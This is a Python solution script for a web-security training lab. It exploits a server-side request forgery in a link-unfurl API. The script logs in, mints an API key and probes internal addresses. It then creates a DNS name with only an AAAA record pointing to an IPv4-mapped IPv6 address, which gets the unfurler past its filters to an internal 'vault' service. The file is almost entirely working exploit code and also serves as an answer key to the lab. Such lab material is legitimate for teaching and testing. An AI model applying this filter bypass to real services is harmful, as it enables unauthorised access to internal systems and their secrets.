#!/usr/bin/env python3
"""REST-VH-01 solution: an AAAA-only name holding ::ffff:<config service> passes all four unfurl layers.

    python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user maya.chen --password ...

Exit 0 once the dashboard shows the lab solved; 2 when the range refuses a step (the patched build).
Standard library only. CORP_NET (default 172.31.93) is the range's internal subnet from the dashboard docs.
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import os
import re
import secrets
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LAB = "rest-vh-01-ipv6-only-name"


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Site:
    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect(),
                                                  urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def request(self, method: str, path: str, form: dict | None = None, body: dict | None = None,
                headers: dict | None = None) -> tuple[int, str]:
        hdrs = dict(headers or {})
        data = None
        if form is not None:
            data = urllib.parse.urlencode(form).encode()
            hdrs["Content-Type"] = "application/x-www-form-urlencoded"
        elif body is not None:
            data = json.dumps(body).encode()
            hdrs["Content-Type"] = "application/json"
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=hdrs)
        try:
            with self.opener.open(req, timeout=60) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read().decode("utf-8", "replace")

    def csrf(self, path: str) -> str:
        _status, page = self.request("GET", path)
        m = re.search(r'name="csrf_token" value="([^"]+)"', page) or \
            re.search(r'<meta name="csrf-token" content="([^"]+)"', page)
        if not m:
            raise SystemExit(f"no CSRF token on {path}")
        return html.unescape(m.group(1))


def sign_in(app: Site, user: str, password: str) -> str:
    status, _ = app.request("POST", "/login", form={"username": user, "password": password,
                                                     "csrf_token": app.csrf("/login")})
    if status not in (302, 303):
        raise SystemExit(f"sign-in as {user} failed (HTTP {status})")
    return app.csrf("/settings/api-keys")


def api_key(app: Site) -> str:
    for _ in range(2):
        token = app.csrf("/settings/api-keys")
        _status, page = app.request("POST", "/settings/api-keys", form={"name": "unfurl test", "csrf_token": token})
        m = re.search(r'id="new-key">([^<]+)<', page)
        if m:
            return html.unescape(m.group(1)).strip()
        for key_id in re.findall(r'action="/settings/api-keys/(\d+)/revoke"', page):     # at the 10-key limit
            app.request("POST", f"/settings/api-keys/{key_id}/revoke", form={"csrf_token": token})
    raise SystemExit("no API key was shown")


def wait_solved(academy: Site, timeout: float = 20) -> bool:
    deadline = time.time() + timeout
    while time.time() < deadline:
        status, text = academy.request("GET", f"/labs/{LAB}/status")
        if status == 200 and json.loads(text).get("solved"):
            return True
        time.sleep(0.5)
    return False


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--app", default="http://127.0.0.1:9080")
    ap.add_argument("--academy", default="http://127.0.0.1:9090")
    ap.add_argument("--user", default="maya.chen")
    ap.add_argument("--password", required=True)
    ap.add_argument("--corp-net", default=os.environ.get("CORP_NET", "172.31.93"))
    args = ap.parse_args()
    app, academy = Site(args.app), Site(args.academy)

    sign_in(app, args.user, args.password)
    key = api_key(app)
    auth = {"Authorization": f"Bearer {key}", "Accept": "application/json"}
    print("1. Signed in as", args.user, "and created an API key")

    def unfurl(url: str) -> tuple[int, dict]:
        status, text = app.request("POST", "/api/v2/unfurl", body={"url": url}, headers=auth)
        try:
            return status, json.loads(text)
        except ValueError:
            return status, {}

    config = f"{args.corp_net}.30"
    print("2. Mapping the layers:")
    for probe in (f"http://[::ffff:{config}]/vault/unfurl", f"http://{config}/vault/unfurl",
                  "http://config.nexalink.internal/vault/unfurl",
                  "http://config.nexalink.internal/vault/unfurl?" + "x" * 30):
        status, out = unfurl(probe)
        print(f"   {probe[:60]:60} -> {status} {out.get('error', {}).get('message', '')}")

    name = f"u{secrets.token_hex(4)}.zone.oast.test"
    token = academy.csrf("/dns")
    status, _ = academy.request("POST", "/dns/records", form={"name": name, "type": "AAAA",
                                                              "value": f"::ffff:{config}", "ttl": "0",
                                                              "csrf_token": token})
    if status not in (200, 302, 303):
        raise SystemExit(f"the DNS page refused the record (HTTP {status})")
    print(f"3. Created {name} AAAA ::ffff:{config} (no A record)")

    url = f"http://{name}/vault/unfurl"
    status, card = unfurl(url)
    print(f"4. POST /api/v2/unfurl {url} -> {status}")
    academy.request("POST", "/dns/records/delete", form={"name": name, "csrf_token": token})
    if status != 200:
        print("   refused:", card.get("error", {}).get("message", ""))
        return 2
    print("   card:", card.get("title"), "|", card.get("description"))
    if wait_solved(academy):
        print("5. The dashboard shows the lab solved")
        return 0
    print("5. The dashboard did not record a solve")
    return 1


if __name__ == "__main__":
    sys.exit(main())
